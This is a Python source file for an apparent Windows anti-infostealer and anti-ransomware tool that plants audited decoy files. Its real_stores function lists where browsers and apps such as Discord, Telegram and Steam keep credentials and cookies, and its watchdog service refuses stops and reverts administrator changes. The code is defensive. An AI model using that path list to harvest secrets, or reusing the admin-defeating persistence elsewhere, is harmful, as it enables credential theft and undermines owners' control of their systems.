    except psutil.NoSuchProcess:
        status, bad_cfg = None, False
    if bad_cfg:  # an admin disabled it, pointed it elsewhere, made it wait for another service or run as another account
        sc("config", WATCH_SERVICE, "type=", "own", "start=", "auto", "binPath=", want, "depend=", "/",
           "obj=", "LocalSystem")
        try:
            watch_service_reset_extra()
        except pywintypes.error as e:
            if e.winerror != 1072:  # 1072 = marked for deletion (e.g. "sc delete" while a handle is open)
                raise
            return "changed" if recreate_and_start_watch_service(want) else "broken"
    if status is None:
        sc("create", WATCH_SERVICE, "binPath=", f'"{OWN_EXE}" --watch-service', "start=", "auto",
           "DisplayName=", "BaitGuard Watch")
        sc("description", WATCH_SERVICE, "Restarts BaitGuard immediately if it is killed")
    sc("failure", WATCH_SERVICE, "reset=", "0", "actions=", "restart/0/restart/0/restart/1000")
    # only a broken service entry is worth re-creating; 1053 (start timeout under load) and 1058
    # (disabled, repaired above) are not: 13 = invalid data, 1069 = logon failure, 1068 = dependency failed,
    # 1072 = still marked for deletion from an earlier attempt
    if status != "running":
        rc = sc("start", WATCH_SERVICE)
        if rc in (13, 1068, 1069, 1072):
            return "changed" if recreate_and_start_watch_service(want) else "broken"
        if rc not in (0, 1056):  # 1056 = already running
            return "nostart"
    if bad_cfg:
        return "changed"
    return None if status == "running" else ("missing" if status is None else "stopped")


def watch_service_config_bad(want):
    """Everything an admin could bend with "sc config", "sc sidtype", "sc privs" or delayed-auto: type, start
    type, program, dependencies, account, service SID type, privileges."""
    import win32service as ws
    scm = ws.OpenSCManager(None, None, ws.SC_MANAGER_CONNECT)
    try:
        h = ws.OpenService(scm, WATCH_SERVICE, ws.SERVICE_QUERY_CONFIG)
        try:
            typ, start, _err, binpath, _grp, _tag, deps, account, _name = ws.QueryServiceConfig(h)
            sid = ws.QueryServiceConfig2(h, ws.SERVICE_CONFIG_SERVICE_SID_INFO)
            privs = ws.QueryServiceConfig2(h, ws.SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO)
            delayed = ws.QueryServiceConfig2(h, ws.SERVICE_CONFIG_DELAYED_AUTO_START_INFO)
        finally:
            ws.CloseServiceHandle(h)
    finally:
        ws.CloseServiceHandle(scm)
    return (typ & 0xFF != ws.SERVICE_WIN32_OWN_PROCESS or start != ws.SERVICE_AUTO_START
            or os.path.normcase(binpath) != os.path.normcase(want) or bool(deps)
            or (account or "").lower() != "localsystem"
            or sid != ws.SERVICE_SID_TYPE_NONE or bool(privs) or bool(delayed))


def watch_service_reset_extra():
    """Service SID type none, no privilege restriction, not delayed (sc cannot set an empty privilege list)."""
    import win32service as ws
    scm = ws.OpenSCManager(None, None, ws.SC_MANAGER_CONNECT)
    try:
        h = ws.OpenService(scm, WATCH_SERVICE, ws.SERVICE_CHANGE_CONFIG)
        try:
            ws.ChangeServiceConfig2(h, ws.SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO, [])
            ws.ChangeServiceConfig2(h, ws.SERVICE_CONFIG_SERVICE_SID_INFO, ws.SERVICE_SID_TYPE_NONE)
            ws.ChangeServiceConfig2(h, ws.SERVICE_CONFIG_DELAYED_AUTO_START_INFO, False)
        finally:
            ws.CloseServiceHandle(h)
    finally:
        ws.CloseServiceHandle(scm)


def recreate_and_start_watch_service(want):
    """Re-create and start; True only if it really runs afterwards."""
    if not recreate_watch_service(want):
        return False
    sc("failure", WATCH_SERVICE, "reset=", "0", "actions=", "restart/0/restart/0/restart/1000")
    return sc("start", WATCH_SERVICE) in (0, 1056)


def recreate_watch_service(want):
    """Last resort when the service no longer starts even with a repaired config (e.g. error 13 after
    "sc sidtype restricted" + "sc privs"): delete and create it fresh.
    Answer: True = created fresh, False = failed (the old service may stay "marked for deletion" until
    every handle is closed; the next self-check tries again)."""
    t = time.time()
    sc("stop", WATCH_SERVICE)
    if sc("delete", WATCH_SERVICE) not in (0, 1060, 1072):  # 1060 = gone already, 1072 = already marked
        return False
    for _ in range(20):  # deletion finishes only once every handle is closed
        if sc("create", WATCH_SERVICE, "binPath=", want, "start=", "auto", "DisplayName=", "BaitGuard Watch") == 0:
            sc("description", WATCH_SERVICE, "Restarts BaitGuard immediately if it is killed")
            log(f"Waechter-Dienst neu eingerichtet ({time.time() - t:.1f} s)")
            return True
        time.sleep(0.5)
    log(f"Waechter-Dienst nicht neu einrichtbar ({time.time() - t:.1f} s)")
    return False


def stop_watch_service(delete=False):
    """Before update/uninstall: otherwise the service starts the old BaitGuard again and locks its files."""
    import psutil
    time.sleep(0.5)  # the service accepts "stop" only after it has seen clean_exit (polled every 0.2 s)
    sc("stop", WATCH_SERVICE)
    for _ in range(50):
        try:
            if psutil.win_service_get(WATCH_SERVICE).status() == "stopped":
                break
        except psutil.NoSuchProcess:
            break
        time.sleep(0.1)
    if delete:
        sc("delete", WATCH_SERVICE)


def watch_loop(stopped, running, start):
    """Service core: BaitGuard gone without a clean exit -> start it again via the task (user session).
    stopped(seconds) waits and says whether the service should end."""
    last = 0.0
    while not stopped(0.2):
        if running():
            last = 0.0  # came up: the next kill gets restarted at once (no 5-s dead time on repeated kills)
            continue
        if clean_exit_marked() and not setup_died() or time.time() - last < 1 or not scheduler_running():
            continue  # quit by the user/setup/update, just started, or Windows shuts down: let it be
        last = time.time()
        start()


def run_watch_service():
    import psutil
    import pywintypes
    import servicemanager
    import win32api
    import win32event
    import win32process
    import win32service
    import win32serviceutil

    seen = {}  # pid -> process handle: its exit code tells a kill from a clean exit

    def running():
        # real path, not just the name: a dummy "BaitGuard.exe" elsewhere must not stop the restart
        me, own = os.getpid(), os.path.normcase(OWN_EXE)
        pids = {p.info["pid"] for p in psutil.process_iter(["exe", "pid"])
                if p.info["pid"] != me and os.path.normcase(p.info["exe"] or "") == own}
        for pid in pids - seen.keys():
            try:
                seen[pid] = win32api.OpenProcess(0x101000, False, pid)  # SYNCHRONIZE | QUERY_LIMITED_INFORMATION
            except pywintypes.error:
                pass
        for pid in list(seen.keys() - pids):
            h = seen.pop(pid)
            # clean exits (quit, shutdown, other instance) return 0; taskkill/TerminateProcess does not.
            # So an admin who writes clean_exit and then kills still gets the restart and the alarm.
            if win32process.GetExitCodeProcess(h) != 0 and os.path.exists(CLEAN_EXIT):
                log("Sauber-beendet-Markierung gefaelscht: BaitGuard wurde abgeschossen - wird neu gestartet")
                with contextlib.suppress(OSError):
                    os.remove(CLEAN_EXIT)
            h.Close()
        return bool(pids)

    def start():
        try:
            restore_task()  # check first: a redirected task must never be run
        except Exception as e:
            log(f"Autostart-Aufgabe nicht repariert: {e!r}")
        # the killed instance still counts as running for a few seconds: /run alone is ignored until then
        subprocess.run([sysexe("schtasks.exe"), "/end", "/tn", "BaitGuard"], capture_output=True,
                       creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.run([sysexe("schtasks.exe"), "/run", "/tn", "BaitGuard"], capture_output=True,
                       creationflags=subprocess.CREATE_NO_WINDOW)

    class Svc(win32serviceutil.ServiceFramework):
        _svc_name_ = WATCH_SERVICE
        _svc_display_name_ = "BaitGuard Watch"

        def __init__(self, args):
            super().__init__(args)
            self.ev = win32event.CreateEvent(None, True, False, None)
            self.stoppable = False

        def GetAcceptedControls(self):
            # "stop" only while setup/update/uninstall has announced it (clean_exit); otherwise "sc stop" is refused
            # by Windows itself. Refusing inside SvcStop would block every later stop with error 1061.
            return win32service.SERVICE_ACCEPT_STOP if self.stoppable else 0

        def SvcStop(self):
            self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
            win32event.SetEvent(self.ev)

        def wait(self, t):
            if clean_exit_marked() != self.stoppable:
                self.stoppable = not self.stoppable
                self.ReportServiceStatus(win32service.SERVICE_RUNNING)
            return win32event.WaitForSingleObject(self.ev, int(t * 1000)) == win32event.WAIT_OBJECT_0

        def SvcDoRun(self):
            watch_loop(self.wait, running, start)

    servicemanager.Initialize()
    servicemanager.PrepareToHostSingle(Svc)
    servicemanager.StartServiceCtrlDispatcher()


def refresh_sysmon_config():
    """The installed Sysmon keeps its old rules after a BaitGuard update: apply the bundled ones once per change."""
    cfg = os.path.join(getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__))), "sysmon-config.xml")
    exe = next((x for x in (os.path.join(os.environ["SystemRoot"], n) for n in ("Sysmon64.exe", "Sysmon64a.exe"))
                if os.path.isfile(x)), None)
    mark = os.path.join(APP_DIR, "sysmon-config.sha256")
    if not (getattr(sys, "frozen", False) and exe and os.path.isfile(cfg)) or load_json(mark, "") == (h := file_sha256(cfg)):
        return
    if subprocess.run([exe, "-c", cfg], capture_output=True, timeout=120, creationflags=subprocess.CREATE_NO_WINDOW).returncode == 0:
        save_json(mark, h)


def remove_own_sysmon():
    """Uninstall: remove Sysmon only if BaitGuard's setup installed it (marker), never a Sysmon of the user."""
    if not os.path.isfile(os.path.join(PROGRAM_DIR, "sysmon", "installed-by-baitguard")):
        return
    for n in ("Sysmon64.exe", "Sysmon64a.exe"):
        exe = os.path.join(os.environ["SystemRoot"], n)
        if os.path.isfile(exe):
            subprocess.run([exe, "-u"], capture_output=True, timeout=120, creationflags=subprocess.CREATE_NO_WINDOW)


def tamper_protection_off():
    """Defender's tamper protection off? Then admin malware can simply switch Defender off. None = unknown."""
    import winreg
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows Defender\Features") as k:
            v = winreg.QueryValueEx(k, "TamperProtection")[0]
    except OSError:
        return None  # no Defender (other antivirus) or not readable
    return v not in (5, 1)  # 5 = on (1 on some builds); 4/0 = off


HANDLE_AUDIT = "{0CCE9223-69AE-11D9-BED3-505054503030}"  # Handle Manipulation


def audit_values():
    """Current audit setting of our two subcategories: guid -> 0 none, 1 success, 2 failure, 3 both.
    From "auditpol /backup": numbers instead of localized words ("Erfolg und Fehler")."""
    import csv, tempfile
    tmp = os.path.join(tempfile.mkdtemp(), "audit.csv")
    try:
        subprocess.run([sysexe("auditpol.exe"), "/backup", f"/file:{tmp}"], check=True, capture_output=True,
                       timeout=30, creationflags=subprocess.CREATE_NO_WINDOW)
        with open(tmp, encoding="utf-8", errors="ignore", newline="") as f:
            return {r[3].upper(): int(r[6]) for r in csv.reader(f)
                    if len(r) > 6 and r[3].upper() in (FILE_SYSTEM_AUDIT, HANDLE_AUDIT) and r[6].isdigit()}
    finally:
        shutil.rmtree(os.path.dirname(tmp), ignore_errors=True)


def set_audit(enable):
    # Success AND failure: the baits are locked, so attacks arrive as "denied"
    # only on a first install (no last_seen yet): on an existing install the setting is already BaitGuard's own
    if enable and not os.path.exists(AUDIT_BEFORE) and not os.path.exists(LAST_SEEN):
        try:  # remember what was set before BaitGuard: the uninstall restores exactly that
            save_json(AUDIT_BEFORE, audit_values())
        except Exception as e:
            log(f"Ueberwachungs-Einstellung nicht gesichert: {e!r}")
    state = "enable" if enable else "disable"
    OWN_AUDIT_CHANGES.append(datetime.datetime.now(datetime.timezone.utc))
    del OWN_AUDIT_CHANGES[:-20]
    subprocess.run([sysexe("auditpol.exe"), "/set", f"/subcategory:{FILE_SYSTEM_AUDIT}", f"/success:{state}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    # "Handle Manipulation: Failure" - so that denied accesses (4656) are logged reliably
    subprocess.run([sysexe("auditpol.exe"), "/set", f"/subcategory:{HANDLE_AUDIT}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def running_in_app_package():
    """Started from a Store/MSIX app (e.g. the Claude app)? Then Windows redirects AppData
    into the app folder: baits end up in the wrong place and Sysmon & co. fail.
    GetCurrentPackageFullName does not always detect this, so test directly: create a probe folder
    and see whether it shows up in a Packages\\...\\LocalCache."""
    import glob
    name = "baitguard_probe_" + os.urandom(4).hex()
    probe = os.path.join(os.environ["APPDATA"], name)
    try:
        os.makedirs(probe)
    except OSError:
        return False
    try:
        pattern = os.path.join(os.environ["LOCALAPPDATA"], "Packages", "*", "LocalCache", "Roaming", name)
        return bool(glob.glob(pattern))
    finally:
        os.rmdir(probe)


class _AuditPolicy(ctypes.Structure):
    _fields_ = [("sub", _GUID), ("info", ctypes.c_ulong), ("cat", _GUID)]


def audit_enabled():
    """Is 'File System: Success and Failure' still active? Unclear -> True (no false alarm)."""
    guid = _GUID(0x0CCE921D, 0x69AE, 0x11D9, (ctypes.c_ubyte * 8)(0xBE, 0xD3, 0x50, 0x50, 0x54, 0x50, 0x30, 0x30))
    pol = ctypes.POINTER(_AuditPolicy)()
    adv = ctypes.windll.advapi32
    if not adv.AuditQuerySystemPolicy(ctypes.byref(guid), 1, ctypes.byref(pol)):
        return True
    try:
        return pol[0].info & 3 == 3
    finally:
        adv.AuditFree(pol)


def enable_security_privilege():
    """Set SACL (Security), set owner and release locked files again (Restore/TakeOwnership)."""
    import win32api, win32security, ntsecuritycon as con
    tok = win32security.OpenProcessToken(win32api.GetCurrentProcess(),
                                         con.TOKEN_ADJUST_PRIVILEGES | con.TOKEN_QUERY)
    privs = [(win32security.LookupPrivilegeValue(None, n), con.SE_PRIVILEGE_ENABLED)
             for n in (win32security.SE_SECURITY_NAME, win32security.SE_RESTORE_NAME,
                       win32security.SE_TAKE_OWNERSHIP_NAME)]
    win32security.AdjustTokenPrivileges(tok, False, privs)


def _sids():
    import win32security
    return [win32security.CreateWellKnownSid(k) for k in
            (win32security.WinWorldSid, win32security.WinBuiltinAdministratorsSid, win32security.WinLocalSystemSid)]


def deny_mask(is_dir):
    # File: nobody may read/write/delete -> even with 1 s delay nothing gets stolen.
    # Folder: nobody may delete/move it or anything in it.
    return (DELETE | DELETE_CHILD) if is_dir else (READ_DATA | WRITE_DATA | APPEND_DATA | DELETE)


def protect(path, is_dir):
    """Locks the bait and sets auditing (SACL) for success and failure.
    Owner = Administrators: malware without admin rights cannot lift the lock again."""
    import win32security, ntsecuritycon as con
    everyone, admins, system = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessDeniedAce(win32security.ACL_REVISION, deny_mask(is_dir), everyone)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, system)
    look = con.FILE_READ_ATTRIBUTES | con.FILE_READ_EA | con.READ_CONTROL | con.SYNCHRONIZE
    if is_dir:
        look |= con.FILE_LIST_DIRECTORY | con.FILE_TRAVERSE
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, look, everyone)  # file stays visible
    sacl = win32security.ACL()
    sacl.AddAuditAccessAce(win32security.ACL_REVISION, DIR_AUDIT if is_dir else FILE_AUDIT, everyone, True, True)
    info = (win32security.OWNER_SECURITY_INFORMATION | win32security.DACL_SECURITY_INFORMATION
            | win32security.PROTECTED_DACL_SECURITY_INFORMATION | win32security.SACL_SECURITY_INFORMATION)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, info, admins, None, dacl, sacl)


def is_protected(path, is_dir):
    """Are lock and auditing still there? (Only an admin could have removed them.)"""
    import win32security
    everyone = _sids()[0]
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                            win32security.DACL_SECURITY_INFORMATION
                                            | win32security.SACL_SECURITY_INFORMATION)
    sacl, dacl = sd.GetSecurityDescriptorSacl(), sd.GetSecurityDescriptorDacl()
    if sacl is None or sacl.GetAceCount() == 0 or dacl is None:
        return False
    need = deny_mask(is_dir)
    for i in range(dacl.GetAceCount()):
        (ace_type, _flags), mask, sid = dacl.GetAce(i)
        if ace_type == win32security.ACCESS_DENIED_ACE_TYPE and sid == everyone and (mask & need) == need:
            return True
    return False


def unlock(path):
    """Lift the lock (only for 'Remove baits')."""
    import win32security, ntsecuritycon as con
    _, admins, _ = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                       win32security.OWNER_SECURITY_INFORMATION
                                       | win32security.DACL_SECURITY_INFORMATION
                                       | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                       admins, None, dacl, None)


def _store_ace(sacl):
    """Index of our read audit entry (Everyone, READ_DATA, not inherited) in the SACL, else None."""
    import win32security
    everyone = _sids()[0]
    for i in range(sacl.GetAceCount() if sacl else 0):
        (ace_type, flags), mask, sid = sacl.GetAce(i)
        if (ace_type == win32security.SYSTEM_AUDIT_ACE_TYPE and sid == everyone and mask == READ_DATA
                and not flags & 0x10):  # INHERITED_ACE (missing in ntsecuritycon)
            return i
    return None


def audit_store(path, is_dir):
    """Real store: ONLY log who reads (SACL). Never lock - browsers/Discord must keep reading it."""
    import win32security, ntsecuritycon as con
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    if _store_ace(sacl) is not None:
        return  # set only when needed: every set creates event 4907
    sacl = sacl or win32security.ACL()
    # Folder: only for the files in it (listing the folder itself would be READ_DATA = event flood)
    flags = (con.OBJECT_INHERIT_ACE | con.INHERIT_ONLY_ACE) if is_dir else 0
    sacl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, flags, READ_DATA, _sids()[0], True, False)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION,
                                       None, None, None, sacl)


def unaudit_store(path):
    import win32security
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    i = _store_ace(sacl)
    if i is not None:
        sacl.DeleteAce(i)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.SACL_SECURITY_INFORMATION, None, None, None, sacl)


def real_stores(appdata, local, baits, progs):
    """Password/cookie stores of actually installed programs: [(path, folder?, name)], without bait paths.
    baits: lowercase bait paths and roots, progs: Program Files folders."""
    import glob

    def installed(*rels):
        return any(glob.glob(os.path.join(glob.escape(d), rel)) for d in list(progs) + [local] for rel in rels)

    out = []
    for name, data, exes in (("Chrome", ("Google", "Chrome"), ("Google\\Chrome\\Application\\chrome.exe",)),
                             # newer Edge lives in EdgeCore\<version>\, Edge\Application keeps only helpers
                             ("Edge", ("Microsoft", "Edge"), ("Microsoft\\Edge\\Application\\msedge.exe",
                                                              "Microsoft\\EdgeCore\\*\\msedge.exe")),
                             ("Brave", ("BraveSoftware", "Brave-Browser"),
                              ("BraveSoftware\\Brave-Browser\\Application\\brave.exe",))):
        if not installed(*exes):
            continue
        data = os.path.join(local, *data, "User Data")
        out.append((os.path.join(data, "Local State"), False, name))
        try:
            profiles = [p for p in os.listdir(data) if p == "Default" or p.startswith("Profile ")]
        except OSError:
            profiles = []
        out += [(os.path.join(data, p, f), False, name) for p in profiles
                for f in ("Login Data", "Web Data", "Network\\Cookies")]
    if any(os.path.isfile(os.path.join(d, "Mozilla Firefox", "firefox.exe")) for d in progs):
        ff = glob.escape(os.path.join(appdata, "Mozilla", "Firefox", "Profiles"))
        out += [(p, False, "Firefox") for f in ("logins.json", "key4.db", "cookies.sqlite")
                for p in glob.glob(os.path.join(ff, "*", f))]
    if os.path.isfile(os.path.join(local, "Discord", "Update.exe")):
        out.append((os.path.join(appdata, "discord", "Local Storage", "leveldb"), True, "Discord"))
    if os.path.isfile(os.path.join(appdata, "Telegram Desktop", "Telegram.exe")):
        out.append((os.path.join(appdata, "Telegram Desktop", "tdata"), True, "Telegram"))
    out.append((os.path.join(local, "Roblox", "LocalStorage", "RobloxCookies.dat"), False, "Roblox"))
    mc = os.path.join(appdata, ".minecraft")
    out += [(p, False, "Minecraft") for pat in ("launcher_accounts*.json", "launcher_msa_credentials*.bin")
            for p in glob.glob(os.path.join(glob.escape(mc), pat))]
    for d in progs:
        steam = os.path.join(d, "Steam")
        if os.path.isfile(os.path.join(steam, "steam.exe")):
            out += [(p, False, "Steam") for p in [os.path.join(steam, "config", "config.vdf"),
                                                   os.path.join(steam, "config", "loginusers.vdf")]
                    + glob.glob(os.path.join(glob.escape(steam), "ssfn*"))]

    def is_bait(p):
        p = p.lower()
        return any(p == b or p.startswith(b + "\\") or b.startswith(p + "\\") for b in baits)

    return [(p, d, n) for p, d, n in out if (os.path.isdir(p) if d else os.path.isfile(p)) and not is_bait(p)]


def audit_real_stores(watcher):
    """Set read auditing on real stores (add missing ones) and tell the watcher."""
    stores = real_stores(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], watcher.paths, PROGRAM_DIRS)
    old = set(load_json(STORES, []))
    done = set(old)
    for path, is_dir, _ in stores:
        try:
            audit_store(path, is_dir)
            done.add(path)
        except Exception as e:
            if path not in STORE_ERRORS:  # not into the log every 15 s
                STORE_ERRORS.add(path)
                log(f"Ueberwachung fuer {path} nicht moeglich: {e!r}")
    if done != old:
        save_json(STORES, sorted(done))
    watcher.stores = [(p.lower(), name) for p, _, name in stores]
    # G58-1: a hardlink to the store has another path but the same file ID (and the same audit rule)
    watcher.store_ids = {fid[0]: name for p, is_dir, name in stores if not is_dir for fid in [file_ident(p)] if fid}


def user_roots():
    """Documents, Desktop, Pictures, Videos, Music (also when moved to OneDrive)."""
    from win32com.shell import shell, shellcon
    out = []
    for csidl in (shellcon.CSIDL_PERSONAL, shellcon.CSIDL_DESKTOPDIRECTORY, shellcon.CSIDL_MYPICTURES,
                  shellcon.CSIDL_MYVIDEO, shellcon.CSIDL_MYMUSIC):
        try:
            d = shell.SHGetFolderPath(0, csidl, None, 0)
        except Exception:
            continue
        if d and os.path.isdir(d) and d not in out:
            out.append(d)
    return out


RENAME_FLAGS = 0x1 | 0x2 | 0x8  # OBJECT_INHERIT | CONTAINER_INHERIT | INHERIT_ONLY: every file below, not the folder


def _rename_ace(sacl):
    """Index of our rename/delete audit entry (Everyone, DELETE, inherited by everything below) in the SACL, else None."""
    import win32security
    everyone = _sids()[0]
    for i in range(sacl.GetAceCount() if sacl else 0):
        (ace_type, flags), mask, sid = sacl.GetAce(i)
        if (ace_type == win32security.SYSTEM_AUDIT_ACE_TYPE and sid == everyone and mask == DELETE
                and flags & 0x1F == RENAME_FLAGS):  # 0x10 = INHERITED_ACE: never one of ours
            return i
    return None


def audit_renames(path, on):
    """Sysmon reports no renaming: an audit entry for DELETE on every file below makes Windows write event 4663
    (with process ID) for each rename/delete. Reads and writes stay silent - no event flood."""
    import win32security
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    i = _rename_ace(sacl)
    if on == (i is not None):
        return  # set only when needed: every set creates event 4907
    if on:
        sacl = sacl or win32security.ACL()
        sacl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, RENAME_FLAGS, DELETE, _sids()[0], True, False)
    else:
        sacl.DeleteAce(i)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION,
                                       None, None, None, sacl)


def audit_user_dirs(watcher):
    """Rename/delete auditing on the user folders (add missing ones) and tell the watcher."""
    roots = user_roots()
    old = set(load_json(USER_AUDIT, []))
    done = set(old)
    for path in roots:
        try:
            audit_renames(path, True)
            done.add(path)
        except Exception as e:
            if path not in STORE_ERRORS:
                STORE_ERRORS.add(path)
                log(f"Ueberwachung fuer {path} nicht moeglich: {e!r}")
    if done != old:
        save_json(USER_AUDIT, sorted(done))
    watcher.user_roots = [os.path.normcase(r).rstrip("\\") + "\\" for r in roots]


def rename_hit(path, roots):
    """Event 4663 DELETE on a document in a user folder: it is gone now and next to it lies "name.docx.xyz" or
    "name.xyz" -> renamed like ransomware does. Moving into the Recycle Bin or plain deleting leaves no such file."""
    p = os.path.normcase(path or "")
    if not any(p.startswith(r) for r in roots):
        return False
    folder, name = os.path.split(p)
    stem, ext = os.path.splitext(name)
    if ext not in DOC_EXT or os.path.exists(path):
        return False
    try:
        names = [e.name.lower() for e in os.scandir(folder)]
    except OSError:
        return False
    for n in names:
        s2, x2 = os.path.splitext(n)
        if not x2:
            continue
        if s2 == name and x2 not in DOWNLOAD_EXT + SIDECAR_EXT:  # name.docx.xyz: only a sidecar is fine, not .zip/.pdf
            return True
        if s2 == stem and not known_ext(x2):  # name.xyz: a converted copy (.webp, .md ...) is fine
            return True
    return False


SIDECAR_EXT = (".xmp", ".aae", ".json", ".xml", ".txt", ".ini", ".bak", ".old", ".lnk", ".url", ".thm", ".srt",
               ".vtt", ".log", ".md5", ".sha1", ".sha256", ".sig", ".asc", ".tmp", ".db", ".dat", ".cfg")
OTHER_TYPES = (".md", ".markdown", ".rst", ".tex", ".webp", ".avif", ".heif", ".mkv", ".webm", ".flac", ".m4a", ".epub")
_MIME = None


def known_ext(ext):
    """Real file type? Ransomware uses made-up endings like .locked. Only sources a normal user cannot write:
    HKCR and mimetypes.guess_type also read HKCU Software\Classes, where malware could register ".locked" itself."""
    global _MIME
    import mimetypes, winreg
    ext = ext.lower()
    if _MIME is None:
        _MIME = mimetypes.MimeTypes()  # built-in table only, never the registry
    if ext in DOC_EXT + DOWNLOAD_EXT + SIDECAR_EXT + OTHER_TYPES or _MIME.guess_type("x" + ext)[0] is not None:
        return True
    try:  # registered machine-wide by an installed program (admin only)
        winreg.CloseKey(winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"Software\Classes" + "\\" + ext, 0,
                                       winreg.KEY_READ | winreg.KEY_WOW64_64KEY))
        return True
    except OSError:
        return False


def bait_dirs(path, root):
    """All folders created by us between bait and root folder."""
    if not root:
        return []
    dirs, d = [], os.path.dirname(path)
    while len(d) > len(root) and os.path.normcase(d).startswith(os.path.normcase(root)):
        dirs.append(d)
        d = os.path.dirname(d)
    return dirs + [root]


def file_ident(path):
    """(file ID, size) - stays the same on move, hardlink and in shadow copies.
    Opens without read right, so it does not trigger an alarm itself."""
    import win32file
    try:
        h = win32file.CreateFile(to_open_path(path), 0, 7, None, win32file.OPEN_EXISTING,
                                 win32file.FILE_FLAG_BACKUP_SEMANTICS, None)
    except Exception:
        return None
    try:
        info = win32file.GetFileInformationByHandle(h)
    finally:
        h.Close()
    # info: attrs, ctime, atime, mtime, volserial, sizeHigh, sizeLow, links, idxHigh, idxLow
    return (info[8] << 32) | info[9], (info[5] << 32) | info[6]


def remove_tree(path):
    """Delete a folder. A junction/symlink is only unlinked, never followed: users can plant one in their profile
    (Python >= 3.8 rmtree already refuses, this does not depend on it)."""
    try:
        os.rmdir(path) if is_reparse(path) else shutil.rmtree(path, ignore_errors=True)
    except OSError:
        pass


def unlink_profile_junctions():
    """The window profile lives in the user-writable %LOCALAPPDATA%: a planted junction there would make this admin
    process create (and on close delete) the profile somewhere else. Remove such links before the window starts."""
    for d in (os.path.dirname(WEBVIEW_DIR), WEBVIEW_DIR, WEBVIEW_DIR + "-updater"):
        if is_reparse(d):
            log(f"Fensterprofil war eine Verknuepfung - entfernt: {d}")
            remove_tree(d)


def is_reparse(path):
    """Junction/symlink? Malware could replace a bait folder with a junction to C:\\Windows
    so that BaitGuard (with admin rights) creates files or changes permissions there."""
    attrs = ctypes.windll.kernel32.GetFileAttributesW(path) & 0xFFFFFFFF  # ctypes returns -1 instead of 0xFFFFFFFF
    return attrs != 0xFFFFFFFF and bool(attrs & 0x400)


def bait_chain(path, root):
    """All paths BaitGuard touches: root folder .. bait. Without root: file, folder and all
    folders above up to the user folder (a junction there could redirect to C:\\Windows)."""
    if root:
        return [path] + bait_dirs(path, root)
    chain, d = [path, os.path.dirname(path)], os.path.dirname(os.path.dirname(path))
    while in_profile(d):
        chain.append(d)
        d = os.path.dirname(d)
    return chain


def lost_bait(path, root):
    """Our bait still lies there but is missing from the list (baits.json lost, e.g. in a power cut)? Own folder:
    it holds only our bait. Desktop/documents: the file carries our lock and auditing, a user's own file never does.
    Without this the bait stayed locked but nobody reacted to it any more."""
    if not os.path.isfile(path):
        return False
    if root:
        return not real_app_moved_in(path, root)
    try:
        return is_protected(path, False)
    except Exception:  # unreadable permissions: not provably ours, hands off
        return False


def install_baits():
    """Places missing baits (again) and sets auditing. Idempotent, runs every 15 s.
    Returns: (state, list of (object, text, alarm?) that an attacker could have caused)."""
    from win32com.shell import shell, shellcon
    problems = []
    if not audit_enabled():  # set only when needed: every set creates event 4719
        problems.append(("Windows-Dateiueberwachung", "war ausgeschaltet - wieder eingeschaltet", True))
        set_audit(True)
    enable_security_privilege()
    desktop = shell.SHGetFolderPath(0, shellcon.CSIDL_DESKTOPDIRECTORY, None, 0)
    documents = shell.SHGetFolderPath(0, shellcon.CSIDL_PERSONAL, None, 0)
    specs = bait_specs(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], desktop, documents)
    specs += [(c["path"], None, BAIT_KINDS[c["kind"]][1]()) for c in custom_baits()]
    contents = {p: c for p, _, c in specs}
    valid = {p: r for p, r, _ in specs}
    # only entries that belong to our baits (baits.json could have been tampered with earlier)
    state = [s for s in load_state() if s.get("path") in valid and s.get("root") == valid[s["path"]]]
    retired = set(load_json(RETIRED, []))
    known = {s["path"] for s in state}
    for path, root, _ in specs:
        # Never write into folders of real programs: only create if the folder does not exist yet.
        # Folder missing -> create it; it holds only our bait (list lost) -> take it over again
        if path not in known and path not in retired and (not os.path.exists(root or path) or lost_bait(path, root)):
            state.append({"path": path, "root": root, "ids": []})
    keep = []
    custom_paths = {c["path"] for c in custom_baits()}
    for s in state:
        try:
            _install_one(s, contents, keep, problems, retired, custom_paths)
        except Exception as e:
            if s not in keep:  # keep entry: the next run tries again
                keep.append(s)
            log(f"Koeder {s['path']} nicht ausgelegt: {e!r}")
